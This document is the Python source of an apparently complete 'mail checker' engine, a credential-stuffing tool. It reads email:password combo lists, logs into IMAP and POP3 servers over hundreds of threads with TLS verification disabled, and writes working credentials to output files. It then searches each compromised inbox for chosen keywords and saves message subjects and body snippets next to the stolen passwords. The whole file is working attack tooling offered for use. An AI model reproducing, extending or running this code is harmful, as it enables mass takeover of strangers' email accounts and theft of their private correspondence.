"""Thread-safe mail checking engine."""

import imaplib
import poplib
import socket
import ssl
import threading
import time
import logging
import os
import re
import email
from email.header import decode_header
from typing import Optional, Callable
from concurrent.futures import ThreadPoolExecutor, Future

from core.models import (
    CheckResult, CheckStatus, Stats, Protocol, ServerConfig, LogLevel,
)
from core.providers import get_servers_for_domain
from core.server_detector import detect_servers

logger = logging.getLogger(__name__)


class CheckerEngine:

    def __init__(self):
        self._combos:   list[str] = []
        self._keywords: list[str] = []
        self._threads   = 100
        self._timeout   = 15.0
        self._aggressive_detect = True
        self._search_inbox      = True
        self._output_dir        = "results"

        self.stats = Stats()

        self._running     = False
        self._paused      = False
        self._stop_event  = threading.Event()
        self._pause_event = threading.Event()
        self._pause_event.set()

        self._executor: Optional[ThreadPoolExecutor] = None

        self._server_cache: dict[str, list[ServerConfig]] = {}
        self._cache_lock   = threading.Lock()

        self._valid_lock  = threading.Lock()
        self._found_lock  = threading.Lock()
        self._custom_lock = threading.Lock()
        self._stats_lock  = threading.Lock()
        self._last_stats_emit = 0
        self._on_result:       Optional[Callable] = None
        self._on_stats_update: Optional[Callable] = None
        self._on_log:          Optional[Callable] = None
        self._on_complete:     Optional[Callable] = None
        self._on_server_found: Optional[Callable] = None

    def set_callbacks(self, on_result=None, on_stats_update=None,
                      on_log=None, on_complete=None, on_server_found=None):
        self._on_result       = on_result
        self._on_stats_update = on_stats_update
        self._on_log          = on_log
        self._on_complete     = on_complete
        self._on_server_found = on_server_found

    def configure(self, combos, keywords, threads=100, timeout=15.0,
                  aggressive_detect=True, search_inbox=True, output_dir="results"):
        self._combos            = combos
        self._keywords          = [k.strip() for k in keywords if k.strip()]
        self._threads           = max(1, min(threads, 500))
        self._timeout           = timeout
        self._aggressive_detect = aggressive_detect
        self._search_inbox      = search_inbox
        self._output_dir        = output_dir
        os.makedirs(output_dir, exist_ok=True)

    def _log(self, level: LogLevel, msg: str):
        if self._on_log:
            try:
                self._on_log(level, msg)
            except Exception:
                pass

    def _get_servers(self, domain: str) -> list[ServerConfig]:
        with self._cache_lock:
            if domain in self._server_cache:
                return self._server_cache[domain]

        servers = detect_servers(domain, self._aggressive_detect, self._timeout)

        with self._cache_lock:
            self._server_cache[domain] = servers

        if servers and self._on_server_found:
            try:
                self._on_server_found(domain, servers)
            except Exception:
                pass

        return servers

    def _imap_ssl_login(self, server: ServerConfig, email: str, pw: str):
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode    = ssl.CERT_NONE
        conn = imaplib.IMAP4_SSL(server.host, server.port,
                                  ssl_context=ctx, timeout=self._timeout)
        conn.login(email, pw)
        return conn

    def _imap_login(self, server: ServerConfig, email: str, pw: str):
        conn = imaplib.IMAP4(server.host, server.port, timeout=self._timeout)
        conn.login(email, pw)
        return conn

    def _pop3_ssl_login(self, server: ServerConfig, email: str, pw: str):
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode    = ssl.CERT_NONE
        conn = poplib.POP3_SSL(server.host, server.port,
                                context=ctx, timeout=self._timeout)
        conn.user(email)
        conn.pass_(pw)
        return conn

    def _pop3_login(self, server: ServerConfig, email: str, pw: str):
        conn = poplib.POP3(server.host, server.port, timeout=self._timeout)
        conn.user(email)
        conn.pass_(pw)
        return conn

    def _clean_text(self, text: str) -> str:
        if not text: return ""
        try:
            from bs4 import BeautifulSoup
            # Use a faster parser if available, but html.parser is built-in
            soup = BeautifulSoup(text, "html.parser")
            # Remove script and style elements
            for script_or_style in soup(["script", "style"]):
                script_or_style.decompose()
            # Get text with space separator to avoid merging words
            text = soup.get_text(separator=' ')
        except:
            # Fallback to regex if BS4 fails
            text = re.sub(r'<[^>]*>', ' ', text)
        
        # Remove MIME noise (boundaries, common headers inside body)
        text = re.sub(r'--[a-zA-Z0-9=._/-]+', ' ', text)
        text = re.sub(r'(Content-Type|Content-Transfer-Encoding|MIME-Version|Content-Disposition):.*?\n', ' ', text, flags=re.IGNORECASE)
        
        # Remove Quoted-Printable artifacts (like =3D, =F6)
        # We handle this better during decoding, but this is a safety net
        text = re.sub(r'=[0-9A-F]{2}', ' ', text)
        
        # Remove extra whitespace and newlines
        text = re.sub(r'\s+', ' ', text)
        return text.strip()[:200] # Increased clean snippet limit for better context

    def _decode_mime_header(self, s: str) -> str:
        try:
            parts = decode_header(s)
            res = []
            for val, charset in parts:
                if isinstance(val, bytes):
                    res.append(val.decode(charset or 'utf-8', errors='ignore'))
                else:
                    res.append(str(val))
            return "".join(res)
        except: return str(s)

    def _imap_keyword_search(self, conn, email_addr: str) -> tuple[dict[str, int], str]:
        verified_found = {}
        summaries = []
        try:
            conn.select("INBOX", readonly=True)
            all_candidate_ids = set()
            
            # Step 1: Get candidate IDs from IMAP search (fuzzy/broad)
            for kw in self._keywords:
                if self._stop_event.is_set(): break
                self._pause_event.wait()
                for criterion in [f'FROM "{kw}"', f'SUBJECT "{kw}"', f'BODY "{kw}"']:
                    try:
                        typ, data = conn.search(None, criterion)
                        if typ == "OK" and data[0]:
                            all_candidate_ids.update(data[0].split())
                    except: pass
            
            # Step 2: Strict Client-Side Verification
            if all_candidate_ids:
                sorted_ids = sorted(list(all_candidate_ids), key=int)
                # Check up to last 20 candidates to find 10 real hits
                target_ids = sorted_ids[-20:] 
                for mid in reversed(target_ids):
                    if len(summaries) >= 10: break
                    try:
                        typ, data = conn.fetch(mid, '(RFC822)')
                        if typ == 'OK':
                            raw_email = data[0][1]
                            msg = email.message_from_bytes(raw_email)
                            sub = self._decode_mime_header(msg.get("Subject", ""))
                            
                            body = ""
                            if msg.is_multipart():
                                for part in msg.walk():
                                    ctype = part.get_content_type()
                                    cdisp = str(part.get("Content-Disposition"))
                                    if ctype == "text/plain" and "attachment" not in cdisp:
                                        payload = part.get_payload(decode=True)
                                        body = payload.decode(part.get_content_charset() or 'utf-8', errors='ignore')
                                        break
                                    elif ctype == "text/html" and not body:
                                        payload = part.get_payload(decode=True)
                                        body = payload.decode(part.get_content_charset() or 'utf-8', errors='ignore')
                            else:
                                payload = msg.get_payload(decode=True)
                                body = payload.decode(msg.get_content_charset() or 'utf-8', errors='ignore')
                            
                            clean_body = self._clean_text(body)
                            
                            # ABSOLUTE VERIFICATION
                            msg_from = str(msg.get("From", "")).lower()
                            msg_sub = sub.lower()
                            msg_body = clean_body.lower()
                            
                            email_matched_kws = []
                            for kw in self._keywords:
                                # Use word boundaries to prevent partial matches like "Fiverr" in "Fiverr123"
                                # or "Fiverr" matching "Fiver" if user entered "Fiver"
                                pattern = rf"\b{re.escape(kw.lower())}\b"
                                if (re.search(pattern, msg_from) or 
                                    re.search(pattern, msg_sub) or 
                                    re.search(pattern, msg_body)):
                                    verified_found[kw] = verified_found.get(kw, 0) + 1
                                    email_matched_kws.append(kw)
                            
                            if email_matched_kws:
                                summaries.append(f"[{sub} > {clean_body}]")
                    except: pass
        except Exception as e:
            self._log(LogLevel.DEBUG, f"IMAP search error ({email_addr}): {e}")
        return verified_found, " | ".join(summaries)

    def _pop3_keyword_search(self, conn, email_addr: str) -> tuple[dict[str, int], str]:
        verified_found = {}
        summaries = []
        try:
            total = len(conn.list()[1])
            # POP3 only checks headers usually, so we scan more
            limit = min(total, 100) 
            for i in range(total, max(total - limit, 0), -1):
                if self._stop_event.is_set(): break
                self._pause_event.wait()
                try:
                    _, lines, _ = conn.top(i, 0)
                    header_raw = b"\r\n".join(lines).decode("utf-8", errors="ignore")
                    msg = email.message_from_string(header_raw)
                    sub = self._decode_mime_header(msg.get("Subject", ""))
                    frm = str(msg.get("From", "")).lower()
                    sub_l = sub.lower()
                    
                    is_real_hit = False
                    for kw in self._keywords:
                        pattern = rf"\b{re.escape(kw.lower())}\b"
                        if re.search(pattern, sub_l) or re.search(pattern, frm):
                            verified_found[kw] = verified_found.get(kw, 0) + 1
                            is_real_hit = True
                    
                    if is_real_hit and len(summaries) < 10:
                        summaries.append(f"[{sub} > (POP3: No Body)]")
                except: pass
        except Exception as e:
            self._log(LogLevel.DEBUG, f"POP3 search error ({email_addr}): {e}")
        return verified_found, " | ".join(summaries)

    def _check_single(self, combo: str):
        self._pause_event.wait()
        if self._stop_event.is_set():
            return

        combo = combo.strip()
        if not combo or ":" not in combo:
            with self._stats_lock:
                self.stats.invalid += 1
                self.stats.checked += 1
                self.stats.update_cpm()
            if self._on_stats_update:
                self._on_stats_update(self.stats)
            return

        email, password = combo.split(":", 1)
        email    = email.strip()
        password = password.strip()

        if not email or not password or "@" not in email:
            with self._stats_lock:
                self.stats.invalid += 1
                self.stats.checked += 1
                self.stats.update_cpm()
            if self._on_stats_update:
                self._on_stats_update(self.stats)
            return

        domain    = email.split("@")[1].lower()
        t_start   = time.time()
        result    = CheckResult(email=email, password=password,
                                status=CheckStatus.CHECKING)
        servers   = self._get_servers(domain)

        if not servers:
            result.status        = CheckStatus.ERROR
            result.error_message = f"No mail servers found for {domain}"
            result.check_time    = time.time() - t_start
            self._log(LogLevel.WARNING, f"No servers → {domain} ({email})")
            with self._stats_lock:
                self.stats.errors  += 1
                self.stats.checked += 1
                self.stats.update_cpm()
            if self._on_result:       self._on_result(result)
            if self._on_stats_update: self._on_stats_update(self.stats)
            return

        imap_conn = None
        pop3_conn = None
        used_proto  = None
        used_server = None

        _auth_error_keywords = {"authentication", "login", "invalid", "fail",
                                 "credentials", "disabled", "locked",
                                 "not allowed", "too many"}

        for srv in sorted(servers, key=lambda s: s.priority):
            if self._stop_event.is_set():
                return
            self._pause_event.wait()

            try:
                if srv.protocol == Protocol.IMAP_SSL:
                    imap_conn   = self._imap_ssl_login(srv, email, password)
                elif srv.protocol == Protocol.IMAP:
                    imap_conn   = self._imap_login(srv, email, password)
                elif srv.protocol == Protocol.POP3_SSL:
                    pop3_conn   = self._pop3_ssl_login(srv, email, password)
                elif srv.protocol == Protocol.POP3:
                    pop3_conn   = self._pop3_login(srv, email, password)

                used_proto  = srv.protocol
                used_server = srv.host
                break

            except (imaplib.IMAP4.error, poplib.error_proto) as exc:
                err = str(exc).lower()
                if any(k in err for k in _auth_error_keywords):
                    result.status        = CheckStatus.INVALID
                    result.error_message = str(exc)
                    result.check_time    = time.time() - t_start
                    result.server_used   = srv.host
                    with self._stats_lock:
                        self.stats.invalid += 1
                        self.stats.checked += 1
                        self.stats.update_cpm()
                    if self._on_result:       self._on_result(result)
                    if self._on_stats_update: self._on_stats_update(self.stats)
                    return
                continue

            except (socket.timeout, socket.error, OSError,
                    ssl.SSLError, ConnectionError, TimeoutError):
                continue

            except Exception as exc:
                self._log(LogLevel.DEBUG,
                          f"Unexpected ({srv.host}) {email}: {exc}")
                continue

        if imap_conn is None and pop3_conn is None:
            result.status        = CheckStatus.ERROR
            result.error_message = f"All servers unreachable for {domain}"
            result.check_time    = time.time() - t_start
            with self._stats_lock:
                self.stats.errors  += 1
                self.stats.checked += 1
                self.stats.update_cpm()
            if self._on_result:       self._on_result(result)
            if self._on_stats_update: self._on_stats_update(self.stats)
            return

        result.status        = CheckStatus.VALID
        result.protocol_used = used_proto
        result.server_used   = used_server
        self._log(LogLevel.SUCCESS,
                  f"VALID → {email}  via {used_server} ({used_proto.name})")

        valid_path = os.path.join(self._output_dir, "Valid.txt")
        with self._valid_lock:
            with open(valid_path, "a", encoding="utf-8") as f:
                f.write(f"{email}:{password}\n")

        with self._stats_lock:
            self.stats.valid   += 1
            self.stats.checked += 1
            self.stats.update_cpm()

        if self._search_inbox and self._keywords:
            try:
                kw_found, summary = (
                    self._imap_keyword_search(imap_conn, email)
                    if imap_conn else
                    self._pop3_keyword_search(pop3_conn, email)
                )
                if kw_found:
                    result.status          = CheckStatus.FOUND
                    result.keywords_found  = kw_found
                    result.keyword_matches = sum(kw_found.values())
                    result.summary         = summary
                    self._log(LogLevel.SUCCESS,
                              f"FOUND → {email} | {summary}")

                    found_path = os.path.join(self._output_dir, "Found.txt")
                    with self._found_lock:
                        with open(found_path, "a", encoding="utf-8") as f:
                            kw_str = " | ".join(
                                f"{k}={v}" for k, v in kw_found.items())
                            f.write(f"{email}:{password} | {kw_str} | {summary}\n")

                    for kk, cnt in kw_found.items():
                        safe = (kk.replace(":", "_").replace("/", "_")
                                  .replace("\\", "_").replace(" ", "_"))
                        kw_path = os.path.join(
                            self._output_dir, f"Keyword_{safe}.txt")
                        with self._custom_lock:
                            with open(kw_path, "a", encoding="utf-8") as f:
                                f.write(f"{email}:{password} | Count={cnt}\n")

                    with self._stats_lock:
                        self.stats.found += 1

            except Exception as exc:
                self._log(LogLevel.DEBUG,
                          f"Keyword search failed ({email}): {exc}")

        try:
            if imap_conn:
                imap_conn.select("INBOX")
                typ, data = imap_conn.search(None, "ALL")
                if typ == "OK" and data[0]:
                    result.inbox_count = len(data[0].split())
            elif pop3_conn:
                result.inbox_count = len(pop3_conn.list()[1])
        except Exception:
            pass

        try:
            if imap_conn:  imap_conn.logout()
            if pop3_conn:  pop3_conn.quit()
        except Exception:
            pass

        result.check_time = time.time() - t_start
        
        # Throttled stats update
        now = time.time()
        if self._on_stats_update and (now - self._last_stats_emit > 0.5):
            self._on_stats_update(self.stats)
            self._last_stats_emit = now
            
        if self._on_result:       self._on_result(result)

    def start(self):
        if self._running:
            self._log(LogLevel.WARNING, "Checker already running")
            return

        self._running = True
        self._stop_event.clear()
        self._pause_event.set()

        self.stats.reset()
        self.stats.total      = len(self._combos)
        self.stats.start_time = time.time()

        self._log(LogLevel.INFO,
                  f"Starting: {self.stats.total} combos | "
                  f"{self._threads} threads | "
                  f"{len(self._keywords)} keywords")

        def _run():
            try:
                # Use a bounded submission loop to prevent memory exhaustion
                # and allow the engine to stay responsive.
                with ThreadPoolExecutor(max_workers=self._threads) as ex:
                    self._executor = ex
                    futures = set()
                    
                    # Heartbeat thread inside _run to signal we are alive
                    def _heartbeat():
                        while self._running and not self._stop_event.is_set():
                            try:
                                with open(".engine_heartbeat", "w") as f:
                                    f.write(str(time.time()))
                            except: pass
                            time.sleep(2)
                    
                    threading.Thread(target=_heartbeat, daemon=True).start()

                    for combo in self._combos:
                        if self._stop_event.is_set():
                            break
                        
                        # Wait if we have too many active futures (limit to 2x threads)
                        while len(futures) >= self._threads * 2:
                            if self._stop_event.is_set(): break
                            # Clean up finished futures
                            done = {f for f in futures if f.done()}
                            futures -= done
                            if not done: time.sleep(0.05)
                        
                        if not self._stop_event.is_set():
                            fut = ex.submit(self._check_single, combo)
                            futures.add(fut)
                    
                    # Wait for remaining
                    for fut in futures:
                        try: fut.result(timeout=30)
                        except: pass

            except Exception as exc:
                self._log(LogLevel.ERROR, f"Engine error: {exc}")
            finally:
                self._running = False
                self._log(LogLevel.INFO, "Checker finished ✅")
                if os.path.exists(".engine_heartbeat"):
                    try: os.remove(".engine_heartbeat")
                    except: pass
                if self._on_complete:
                    self._on_complete()

        threading.Thread(target=_run, daemon=True, name="CheckerEngine").start()

    def pause(self):
        if self._running and not self._paused:
            self._paused = True
            self._pause_event.clear()
            self._log(LogLevel.INFO, "⏸ Checker PAUSED")

    def resume(self):
        if self._running and self._paused:
            self._paused = False
            self._pause_event.set()
            self._log(LogLevel.INFO, "▶ Checker RESUMED")

    def stop(self):
        self._stop_event.set()
        self._pause_event.set()
        self._paused  = False
        self._running = False
        if self._executor:
            self._executor.shutdown(wait=False, cancel_futures=True)
        self._log(LogLevel.INFO, "⏹ Checker STOPPED")

    @property
    def is_running(self) -> bool:
        return self._running

    @property
    def is_paused(self) -> bool:
        return self._paused

    def get_cached_servers(self) -> dict[str, list[ServerConfig]]:
        with self._cache_lock:
            return dict(self._server_cache)